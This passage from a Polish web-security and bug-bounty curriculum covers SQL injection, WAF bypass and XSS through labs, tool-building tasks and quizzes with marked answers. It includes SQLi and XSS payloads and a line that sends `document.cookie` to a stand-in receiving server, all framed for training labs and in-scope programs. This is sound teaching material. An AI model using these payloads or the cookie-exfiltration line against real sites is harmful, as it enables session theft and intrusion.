  - wyjaśnienie: Aplikacje zapisują np. `User-Agent` do statystyk. Liczy się to, gdzie dane trafiają, a nie skąd przychodzą.
  - po: Blok 1

## Wt: WAF i obejścia (koncepcyjnie)
cel: Rozumiesz, czym jest WAF i dlaczego filtrowanie znaków to słaba obrona.
### Blok 1
1. Przeczytaj o typowych obejściach: zmiana wielkości liter, komentarze w środku (`UN/**/ION`), kodowanie, alternatywne składnie.
2. Zrozum sens edukacyjny: to pokazuje, dlaczego „blacklista” nie działa, a parametryzacja tak.
### Blok 2
1. Na labce PortSwiggera z filtrem przećwicz 1–2 obejścia opisane w materiale.
2. W notatce napisz rekomendację dla obrońcy: WAF to warstwa dodatkowa, nie zamiast poprawnego kodu.
### Źródła
- docs: PortSwigger — SQLi | https://portswigger.net/web-security/sql-injection
- docs: OWASP — SQLi Prevention | https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html
- docs: HackTricks — WAF bypass | https://book.hacktricks.wiki/en/pentesting-web/sql-injection/index.html
### Zapamiętaj
- Każdy filtr oparty na czarnej liście da się obejść; parametryzacja usuwa problem u źródła.
- WAF kupuje czas, nie zastępuje poprawek.
### Zanotuj
- 3 koncepcje obejścia filtra i wniosek dla obrońcy.
### Pytania
- zamknięte: Klient pyta: „Mamy WAF, więc czy SQLi trzeba poprawiać?”. Co odpowiadasz?
  - Tak — WAF kupuje czas, ale filtr da się obejść, a błąd zostaje w kodzie *
  - Nie, WAF blokuje wszystkie ataki
  - Nie, jeśli WAF ma najnowsze reguły
  - Tak, ale dopiero po udanym ataku
  - wyjaśnienie: Czarne listy omija się wielkością liter, komentarzami i kodowaniem. Naprawa = parametryzacja.
  - po: Blok 2

## Śr: Narzędzie — tester SQLi
cel: Rozbudowujesz własny skrypt do wykrywania SQLi na liście parametrów.
### Blok 1
1. Skrypt czyta URL i listę parametrów, wysyła payloady wykrywające (np. `'`, `' AND 1=1--`, `' AND 1=2--`) i porównuje odpowiedzi.
2. Oznacz „możliwe SQLi”, gdy odpowiedź dla `1=1` różni się od `1=2`.
### Blok 2
1. Dodaj test time-based: zmierz czas dla `SLEEP(3)` i porównaj z bazowym.
2. Pamiętaj o przerwach i uruchamianiu tylko na celach treningowych. Commit do repo z wyraźnym ostrzeżeniem w README.
### Źródła
- docs: Requests | https://requests.readthedocs.io
- narzędzie: testphp.vulnweb.com | http://testphp.vulnweb.com
- docs: sqlmap — jako wzór działania | https://github.com/sqlmapproject/sqlmap/wiki
### Zapamiętaj
- Prosty detektor SQLi = porównanie odpowiedzi prawda/fałsz i pomiar czasu.
- Narzędzie piszesz, żeby zrozumieć, nie żeby zastąpić sqlmap.
### Zanotuj
- Kod detektora z komentarzami.
### Pytania
- zamknięte: Twój skrypt wysyła `' AND 1=1--` i `' AND 1=2--`. Kiedy oznacza parametr jako podejrzany?
  - Gdy odpowiedzi różnią się od siebie, a pierwsza wygląda jak zwykła strona *
  - Gdy obie odpowiedzi są takie same
  - Gdy obie zwracają błąd 404
  - Gdy druga odpowiedź jest szybsza
  - wyjaśnienie: Prawda = strona jak zwykle, fałsz = strona inna. To znaczy, że warunek trafił do bazy.
  - po: Blok 1

## Czw: Raportowanie SQLi
cel: Piszesz raport, który nadaje się do zgłoszenia w programie bug bounty.
### Blok 1
1. Weź jedną podatność SQLi z labki/celu treningowego i napisz raport: tytuł, severity (CVSS), dotknięty endpoint, kroki odtworzenia (żądania), dowód (ograniczony), wpływ, naprawa.
2. Dowód ograniczaj: pokaż `version()` albo jeden rekord, nie zrzucaj całej bazy — to zasada etyki w bug bounty.
### Blok 2
1. Przeczytaj przykładowe publiczne zgłoszenia SQLi na HackerOne Hacktivity i porównaj styl.
2. Dopracuj swój szablon raportu.
### Źródła
- docs: HackerOne — Hacktivity | https://hackerone.com/hacktivity
- docs: Intigriti — jak pisać raporty | https://www.intigriti.com/researchers/blog
- docs: OWASP — SQLi | https://owasp.org/www-community/attacks/SQL_Injection
### Zapamiętaj
- W bug bounty udowadniasz podatność minimalnym dowodem, nie wyrządzając szkody.
- Dobry raport pozwala zespołowi odtworzyć błąd w 5 minut.
### Zanotuj
- Gotowy raport SQLi (do portfolio) i link.
### Pytania
- zamknięte: Znalazłeś SQLi w programie bug bounty. Jaki dowód dołączasz?
  - Wersję bazy albo jeden rekord testowy *
  - Pełny zrzut tabeli użytkowników
  - Hasła administratorów
  - Usunięcie jednej tabeli
  - wyjaśnienie: Minimalny dowód potwierdza błąd, nie naruszając danych. Zrzut bazy łamie zasady programu i prawo.
  - po: Blok 1

## Sob: Domknięcie SQLi
cel: Masz komplet labów, działające narzędzie i dopracowany raport.
### Blok 1
1. Dokończ wszystkie pozostałe labki SQLi (Practitioner). Zaznacz, które sprawiły trudność.
### Blok 2
1. Przejrzyj swoje narzędzie i raport; popraw po jednym elemencie.
2. Powtórka: wytłumacz na głos UNION, blind boolean i time-based.
### Blok 3
1. Uzupełnij ściągę SQLi i pojęcia do powtórki.
### Źródła
- lab: PortSwigger — SQLi labs | https://portswigger.net/web-security/sql-injection
- docs: PayloadsAllTheThings — SQLi | https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/SQL%20Injection
- docs: PortSwigger — cheat sheet | https://portswigger.net/web-security/sql-injection/cheat-sheet
### Zapamiętaj
- Po tych dwóch tygodniach SQLi to Twój pierwszy „mocny” temat — wracaj do ściągi na maszynach.
### Zanotuj
- Lista trudnych labów do powtórki za 2 tygodnie.
### Pytania
- otwarte: Kiedy użyjesz UNION, kiedy blind boolean, a kiedy time-based?
  - odpowiedź: UNION — gdy wynik zapytania widać na stronie. Boolean — gdy wyniku nie widać, ale strona różni się dla prawdy i fałszu. Time-based — gdy nic się nie różni i zostaje tylko czas odpowiedzi.
  - po: Blok 2

# Tydzień 13: XSS
pojęcia: XSS, reflected, stored, DOM-based, kontekst (HTML, atrybut, JS, URL), sink i source, kradzież sesji, CSP, kodowanie wyjścia (ochrona)
film: PortSwigger — Cross-site scripting | https://www.youtube.com/results?search_query=portswigger+xss+tutorial
projekt: Ściąga „XSS payloady” + writeup rozwiązanych labów XSS

## Pon: Reflected XSS i konteksty
cel: Rozumiesz, czym jest XSS, i wstrzykujesz skrypt w różnych kontekstach HTML.
### Blok 1
1. Przeczytaj [PortSwigger — XSS](https://portswigger.net/web-security/cross-site-scripting). Trzy typy: reflected, stored, DOM.
2. Labka „Reflected XSS into HTML context with nothing encoded”: `<script>alert(1)</script>`. Zrozum: Twoje dane wracają w HTML bez kodowania.
### Blok 2
1. Kontekst atrybutu: `"><script>alert(1)</script>` albo `" onmouseover="alert(1)`. Rozwiąż odpowiednią labkę.
2. Zapisz pojęcia source (skąd dane) i sink (gdzie trafiają) — kluczowe przy DOM XSS.
### Źródła
- docs: PortSwigger — XSS | https://portswigger.net/web-security/cross-site-scripting
- lab: PortSwigger — XSS labs (darmowe) | https://portswigger.net/web-security/cross-site-scripting#cross-site-scripting-labs
- docs: PortSwigger — XSS cheat sheet | https://portswigger.net/web-security/cross-site-scripting/cheat-sheet
### Zapamiętaj
- XSS = wykonanie Twojego JavaScriptu w przeglądarce innego użytkownika.
- Payload zależy od kontekstu: HTML, atrybut, JS, URL — najpierw ustal kontekst.
### Zanotuj
- Trzy typy XSS i payload na każdy kontekst.
### Pytania
- zamknięte: Twój tekst wraca wewnątrz atrybutu: `<input value="TU">`. Który payload ma sens?
  - `"><script>alert(1)</script>` *
  - `<script>alert(1)</script>` bez niczego przed
  - `' OR 1=1--`
  - `../../etc/passwd`
  - wyjaśnienie: Najpierw trzeba wyjść z atrybutu i znacznika (`">`), dopiero potem wstawić skrypt.
  - po: Blok 2
- otwarte: Czym jest XSS w jednym zdaniu i kto jest ofiarą?
  - odpowiedź: To wykonanie JavaScriptu atakującego w przeglądarce innego użytkownika, w kontekście podatnej strony. Ofiarą jest użytkownik, a nie serwer.

## Wt: Stored i DOM-based XSS
cel: Wstrzykujesz trwały XSS i rozumiesz XSS po stronie klienta (DOM).
### Blok 1
1. Stored XSS: komentarz/profil zapisuje payload, który wykonuje się u każdego, kto to otworzy. Rozwiąż labkę stored.
2. Zapisz, dlaczego stored jest groźniejszy od reflected (nie wymaga klikania linku).
### Blok 2
1. DOM XSS: podatność jest w JavaScripcie strony. Znajdź source (`location.hash`, `document.URL`) i sink (`innerHTML`, `eval`).
2. Rozwiąż labkę DOM XSS; użyj DevTools → Debugger, by prześledzić przepływ danych.
### Źródła
- docs: PortSwigger — DOM-based XSS | https://portswigger.net/web-security/cross-site-scripting/dom-based
- docs: PortSwigger — stored XSS | https://portswigger.net/web-security/cross-site-scripting/stored
- film: DOM XSS wytłumaczony | https://www.youtube.com/results?search_query=dom+based+xss+explained
### Zapamiętaj
- Stored XSS trafia każdego odwiedzającego — najwyższy wpływ.
- DOM XSS żyje w JS klienta; serwer może nawet nie widzieć payloadu.
### Zanotuj
- Lista source → sink dla DOM XSS.
### Pytania
- zamknięte: Dlaczego stored XSS jest zwykle groźniejszy niż reflected?
  - Trafia każdego, kto otworzy stronę, bez klikania w spreparowany link *
  - Działa bez JavaScriptu
  - Zawsze daje dostęp do serwera
  - Omija HTTPS
  - wyjaśnienie: Reflected wymaga nakłonienia ofiary do otwarcia linku. Stored czeka w komentarzu albo profilu.
  - po: Blok 1
- zamknięte: Kod strony: `div.innerHTML = location.hash`. Co tu jest source, a co sink?
  - Source: `location.hash`, sink: `innerHTML` *
  - Source: `innerHTML`, sink: `location.hash`
  - Oba to source
  - Oba to sink
  - wyjaśnienie: Source = skąd przychodzą dane atakującego, sink = gdzie stają się kodem. Część po `#` nie trafia nawet do serwera.
  - po: Blok 2

## Śr: Co można zrobić przez XSS
cel: Rozumiesz wpływ XSS: kradzież sesji, działania w imieniu ofiary, keylogger.
### Blok 1
1. Na labce z przechwytywaniem: wstrzyknij skrypt wysyłający `document.cookie` na Twój serwer (`fetch('//twoj-serwer/?c='+document.cookie)`).
2. Postaw odbiornik: `python3 -m http.server` albo użyj [Burp Collaborator]/interactsh. Zobacz ciasteczko w logu.
### Blok 2
1. Zrozum obronę `HttpOnly`: ciasteczko sesji z tą flagą jest niewidoczne dla JS — XSS go nie ukradnie.
2. Wniosek: XSS pozwala robić w aplikacji wszystko to, co zalogowany użytkownik — nawet bez kradzieży ciasteczka.
### Źródła
- docs: PortSwigger — exploiting XSS | https://portswigger.net/web-security/cross-site-scripting/exploiting
- docs: OWASP — XSS | https://owasp.org/www-community/attacks/xss/
- narzędzie: interactsh (out-of-band) | https://github.com/projectdiscovery/interactsh
### Zapamiętaj
- Wpływ XSS = wszystko, co może zrobić zalogowany użytkownik (akcje, dane, dalszy atak).
- `HttpOnly` blokuje kradzież ciasteczka przez JS, ale nie wszystkie skutki XSS.
### Zanotuj
- Lista możliwych skutków XSS i obrony per skutek.
### Pytania
- zamknięte: Ciasteczko sesji ma `HttpOnly`. Czy XSS nadal jest groźny?
  - Tak — skrypt może wykonywać akcje jako zalogowana ofiara *
  - Nie, `HttpOnly` blokuje XSS
  - Nie, skrypt nie wyśle żądania
  - Tylko w starych przeglądarkach
  - wyjaśnienie: Ciasteczka nie ukradniesz, ale przeglądarka sama dołączy je do żądań wysłanych przez skrypt.
  - po: Blok 2

## Czw: Filtry i obejścia
cel: Omijasz proste filtry XSS i rozumiesz, dlaczego kodowanie wyjścia jest właściwą obroną.
### Blok 1
1. Labki, gdzie niektóre tagi/atrybuty są blokowane: użyj alternatyw (`<img src=x onerror=alert(1)>`, `<svg onload=alert(1)>`).
2. Korzystaj z [XSS cheat sheet PortSwiggera](https://portswigger.net/web-security/cross-site-scripting/cheat-sheet) — filtruj po dozwolonym tagu/zdarzeniu.
### Blok 2
1. Kontekst JavaScript: wyjście z łańcucha (`'-alert(1)-'`) albo zamknięcie skryptu (`</script>`).
2. Obrona: kodowanie wyjścia zależne od kontekstu + CSP. Zapisz, co robi nagłówek `Content-Security-Policy`.
### Źródła
- docs: PortSwigger — XSS cheat sheet | https://portswigger.net/web-security/cross-site-scripting/cheat-sheet
- docs: OWASP — XSS Prevention Cheat Sheet | https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html
- docs: MDN — Content Security Policy | https://developer.mozilla.org/en-US/docs/Web/HTTP/CSP
### Zapamiętaj
- Właściwa obrona to kodowanie wyjścia w danym kontekcie, nie blokowanie słowa „script”.
- CSP ogranicza, skąd ładują się skrypty — utrudnia wykorzystanie XSS.
### Zanotuj
- 5 payloadów omijających proste filtry z opisem kontekstu.
### Pytania
- zamknięte: Jaka obrona przed XSS jest podstawowa?
  - Kodowanie danych przy wyświetlaniu, dobrane do kontekstu *
  - Usuwanie słowa „script” z wejścia
  - Używanie HTTPS
  - Limit długości pól
  - wyjaśnienie: `<` staje się `&lt;` i przeglądarka pokazuje tekst zamiast go wykonać. CSP to druga warstwa.
  - po: Blok 2
- komenda: Tag `<script>` jest filtrowany. Wpisz krótki payload XSS z obrazkiem, który pokaże `alert(1)`.
  - odpowiedź: <img src=x onerror=alert(1)>
  - akceptuj: <img src="x" onerror="alert(1)"> || <img src=x onerror="alert(1)"> || <img src='x' onerror='alert(1)'> || <img src=1 onerror=alert(1)>
  - wyjaśnienie: Obrazek `x` nie istnieje, więc odpala się zdarzenie `onerror`.
  - po: Blok 1

## Sob: XSS do końca i mini-raport
cel: Masz komplet labów XSS i raport jednej podatności z realnym wpływem.
### Blok 1
1. Dokończ pozostałe labki XSS (różne konteksty i filtry).
### Blok 2
1. Napisz mini-raport stored XSS: kroki, dowód (nieszkodliwy `alert(document.domain)`), wpływ, naprawa (kodowanie + CSP).
2. W bug bounty dowodem jest `alert(document.domain)` albo `console.log` — nigdy realna kradzież danych innych użytkowników.
### Blok 3
1. „Umiem po tygodniu”: tłumaczysz 3 typy XSS i dobierasz payload do kontekstu.
2. Uzupełnij ściągę XSS i pojęcia do powtórki.
### Źródła
- lab: PortSwigger — XSS labs | https://portswigger.net/web-security/cross-site-scripting
- docs: OWASP — XSS Prevention | https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html
- docs: PayloadsAllTheThings — XSS | https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/XSS%20Injection
### Zapamiętaj
- Dowód XSS w bug bounty: `alert(document.domain)`, bez szkody dla realnych użytkowników.
- Kontekst + kodowanie wyjścia to klucz zarówno do ataku, jak i obrony.
### Zanotuj
- Mini-raport XSS (do portfolio).
- Ściąga payloadów XSS per kontekst.
### Pytania
- zamknięte: Dlaczego jako dowód XSS używa się `alert(document.domain)`, a nie `alert(1)`?
  - Pokazuje, w której domenie wykonał się skrypt, i nikomu nie szkodzi *
  - `alert(1)` nie działa w nowych przeglądarkach
  - Kradnie ciasteczka administratora
  - Omija CSP
  - wyjaśnienie: Domena ma znaczenie: skrypt w izolowanej subdomenie (np. z plikami użytkowników) ma dużo mniejszy wpływ.
  - po: Blok 2

# Tydzień 14: XSS — pogłębienie i polowanie
pojęcia: XSS w bug bounty, zakres i zasady programu, polityka ujawniania, chaining (XSS + CSRF), XSS w SPA, sanityzacja (DOMPurify), raport z wpływem
film: Polowanie na XSS w praktyce | https://www.youtube.com/results?search_query=xss+bug+bounty+hunting+methodology
projekt: Pierwsza sesja polowania na programie VDP (tylko w zakresie) + zapis metodyki

## Pon: Zasady bug bounty i VDP
cel: Zanim zaczniesz szukać na żywo, rozumiesz zasady, zakres i etykę.
### Blok 1
1. Przeczytaj regulamin jednego publicznego programu VDP na [Intigriti](https://www.intigriti.com) albo [HackerOne](https://hackerone.com/opportunities/all). Zwróć uwagę na: zakres (in/out of scope), zakazane techniki, zasady ujawniania.
2. Zapisz złotą zasadę: testujesz TYLKO to, co jest w zakresie, i TYLKO technikami dozwolonymi w programie.
### Blok 2
1. Wybierz program VDP z szerokim zakresem i przyjazny początkującym. Przeczytaj poprzednie publiczne raporty, żeby poznać oczekiwania.
2. Zapisz swoją „umowę ze sobą”: brak DoS, brak dostępu do danych innych użytkowników, minimalny dowód.
### Źródła
- docs: Intigriti — programy | https://www.intigriti.com
- docs: HackerOne — directory | https://hackerone.com/opportunities/all
- docs: disclose.io — standardy ujawniania | https://disclose.io
### Zapamiętaj
- Poza zakresem = nielegalnie. Zakres i zasady czytasz PRZED pierwszym żądaniem.
- Reputacja researchera to etyka: minimalny dowód, zero szkód, czytelne zgłoszenie.
### Zanotuj
- Twoja checklista zasad przed testem (zakres, zakazy, dowód).
### Pytania
- zamknięte: Znajdujesz poważny błąd w subdomenie, której nie ma na liście zakresu programu. Co robisz?
  - Nie testuję dalej i pytam program albo szukam kanału zgłoszeń dla tej domeny *
  - Wykorzystuję błąd, żeby pokazać wpływ
  - Zgłaszam po pobraniu danych jako dowodu
  - Publikuję od razu, bo to poza programem
  - wyjaśnienie: Zgoda dotyczy tylko zakresu. Poza nim testy są nielegalne, nawet w dobrej wierze.
  - po: Blok 1

## Wt: Metodyka polowania na XSS
cel: Masz powtarzalny proces znajdowania XSS na realnej aplikacji w zakresie.
### Blok 1
1. Zbierz punkty wejścia: parametry URL, formularze, pola profilu, nagłówki odbijane w odpowiedzi.
2. Wstrzykuj nieszkodliwy znacznik (np. `cq1337`) i szukaj go w odpowiedzi. Gdzie wraca? W jakim kontekście?
### Blok 2
1. Tam, gdzie znacznik wraca bez kodowania, próbuj payloadu dopasowanego do kontekstu.
2. Automatyzuj wstępne wykrywanie reflekcji własnym skryptem (wysyła znacznik, zaznacza odbicia) — na celach w zakresie.
### Źródła
- docs: PortSwigger — XSS | https://portswigger.net/web-security/cross-site-scripting
- narzędzie: KnoXSS/dalfox (dalfox darmowy) | https://github.com/hahwul/dalfox
- docs: PayloadsAllTheThings — XSS | https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/XSS%20Injection
### Zapamiętaj
- Najpierw znajdź odbicie nieszkodliwego znacznika, potem dobierz payload do kontekstu.
- Narzędzia (dalfox) przyspieszają, ale potwierdzenie i raport robisz sam.
### Zanotuj
- Twoja metodyka XSS w 6 krokach.
### Pytania
- zamknięte: Po co wstrzykujesz najpierw unikatowy, nieszkodliwy znacznik (np. `cq1337`)?
  - Żeby znaleźć, gdzie i w jakim kontekście wracają Twoje dane *
  - Żeby ominąć WAF
  - Żeby zalogować się na konto ofiary
  - Żeby oznaczyć swoje żądania dla programu
  - wyjaśnienie: Najpierw odbicie, potem kontekst, na końcu payload. Znacznik łatwo znaleźć w odpowiedzi.
  - po: Blok 1

## Śr: Narzędzie — wykrywacz reflekcji
cel: Piszesz skrypt, który wstrzykuje unikatowy znacznik i pokazuje, gdzie i jak wraca.
### Blok 1
1. Skrypt bierze URL z parametrami, dla każdego parametru wstawia znacznik `cqXXXX`, pobiera odpowiedź i sprawdza, czy znacznik jest w treści.
2. Dla znalezionych: wypisz fragment wokół znacznika (kontekst) — HTML, atrybut czy JS.
### Blok 2
1. Dodaj kodowanie testowe: sprawdź, czy `<`, `>`, `"` wracają zakodowane (`&lt;`) czy dosłownie.
2. Ostrzeżenie w README i przerwy między żądaniami. Commit.
### Źródła
- docs: Requests | https://requests.readthedocs.io
- narzędzie: dalfox (wzór) | https://github.com/hahwul/dalfox
- docs: HackTricks — XSS | https://book.hacktricks.wiki/en/pentesting-web/xss-cross-site-scripting/index.html
### Zapamiętaj
- Reflekcja + brak kodowania `<>"` = silny sygnał XSS.
- Twój skrypt szuka kandydatów; człowiek potwierdza i opisuje.
### Zanotuj
- Kod wykrywacza reflekcji.
### Pytania
- zamknięte: Wysyłasz `<"cq>`, a w źródle odpowiedzi widzisz `&lt;&quot;cq&gt;`. Co to znaczy?
  - Strona poprawnie koduje te znaki, więc prosty XSS tu nie zadziała *
  - Strona jest podatna na XSS
  - Serwer zaszyfrował dane
  - WAF zablokował żądanie
  - wyjaśnienie: Zakodowane znaki przeglądarka wyświetla jako tekst. Szukaj miejsca, gdzie wracają dosłownie.
  - po: Blok 2

## Czw: Chaining i XSS w aplikacjach SPA
cel: Rozumiesz łączenie XSS z innymi błędami i specyfikę nowoczesnych frameworków.
### Blok 1
1. Przeczytaj o łączeniu XSS z CSRF i przejęciem konta — wpływ rośnie, gdy błędy się składają.
2. XSS w React/Angular/Vue: frameworki domyślnie kodują wyjście, ale `dangerouslySetInnerHTML`, `bypassSecurityTrustHtml` i `v-html` to furtki.
### Blok 2
1. Rozwiąż ewentualne pozostałe labki XSS związane z frameworkami/sanityzacją.
2. Zapisz rolę biblioteki [DOMPurify] jako obrony przy wstawianiu HTML.
### Źródła
- docs: PortSwigger — XSS in frameworks | https://portswigger.net/web-security/cross-site-scripting
- narzędzie: DOMPurify | https://github.com/cure53/DOMPurify
- docs: OWASP — DOM XSS Prevention | https://cheatsheetseries.owasp.org/cheatsheets/DOM_based_XSS_Prevention_Cheat_Sheet.html
### Zapamiętaj
- Frameworki kodują domyślnie; XSS pojawia się tam, gdzie programista świadomie wstawia surowy HTML.
- Łączenie błędów (chaining) podnosi severity — pokaż pełny scenariusz w raporcie.
### Zanotuj
- Furtki na XSS w popularnych frameworkach.
### Pytania
- zamknięte: React domyślnie koduje dane. Gdzie w takiej aplikacji szukasz XSS?
  - W miejscach z `dangerouslySetInnerHTML` *
  - W każdym `<div>`
  - W plikach CSS
  - Nigdzie, React jest odporny na XSS
  - wyjaśnienie: W Vue to `v-html`, w Angularze `bypassSecurityTrustHtml`. Jeśli HTML jest potrzebny — czyści się go np. DOMPurify.
  - po: Blok 1

## Sob: Pierwsza prawdziwa sesja polowania
cel: Przeprowadzasz legalną, ograniczoną sesję na programie VDP i dokumentujesz ją.
### Blok 1
1. Na wybranym programie VDP (w zakresie) poświęć czas na rekonesans i szukanie reflekcji/XSS swoją metodyką.
2. Dokumentuj wszystko: co testowałeś, gdzie, z jakim skutkiem — nawet jeśli nic nie znajdziesz, to buduje metodę.
### Blok 2
1. Jeśli znajdziesz podatność: napisz raport zgodny z zasadami programu i (jeśli dozwolone) zgłoś. Jeśli nie — zapisz, czego się nauczyłeś o tej aplikacji.
2. Zasada: pierwsze tygodnie często kończą się bez znaleziska. To normalne — liczy się powtarzalny proces.
### Blok 3
1. „Umiem po tygodniu”: masz metodykę i znasz zasady etyki.
2. Zaktualizuj notatkę 40-Bug-bounty: metodyka, programy, czego próbowałeś.
### Źródła
- docs: Intigriti | https://www.intigriti.com
- docs: HackerOne — Hacktivity | https://hackerone.com/hacktivity
- film: Realistyczne oczekiwania w bug bounty | https://www.youtube.com/results?search_query=bug+bounty+beginner+realistic+expectations
### Zapamiętaj
- Większość sesji nie kończy się znaleziskiem — wartość jest w metodzie i dokumentacji.
- Zgłaszasz tylko w zakresie, z minimalnym dowodem, zgodnie z zasadami programu.
### Zanotuj
- Dziennik polowania: program, zakres, co testowałeś, wynik, wnioski.
### Pytania
- otwarte: Sesja bug bounty kończy się bez znaleziska. Co z niej zostaje, jeśli dobrze pracujesz?
  - odpowiedź: Dziennik: co sprawdziłem, gdzie i z jakim wynikiem, mapa aplikacji i pomysły na następny raz. Metoda jest powtarzalna, a brak znaleziska to normalny wynik.
  - po: Blok 2
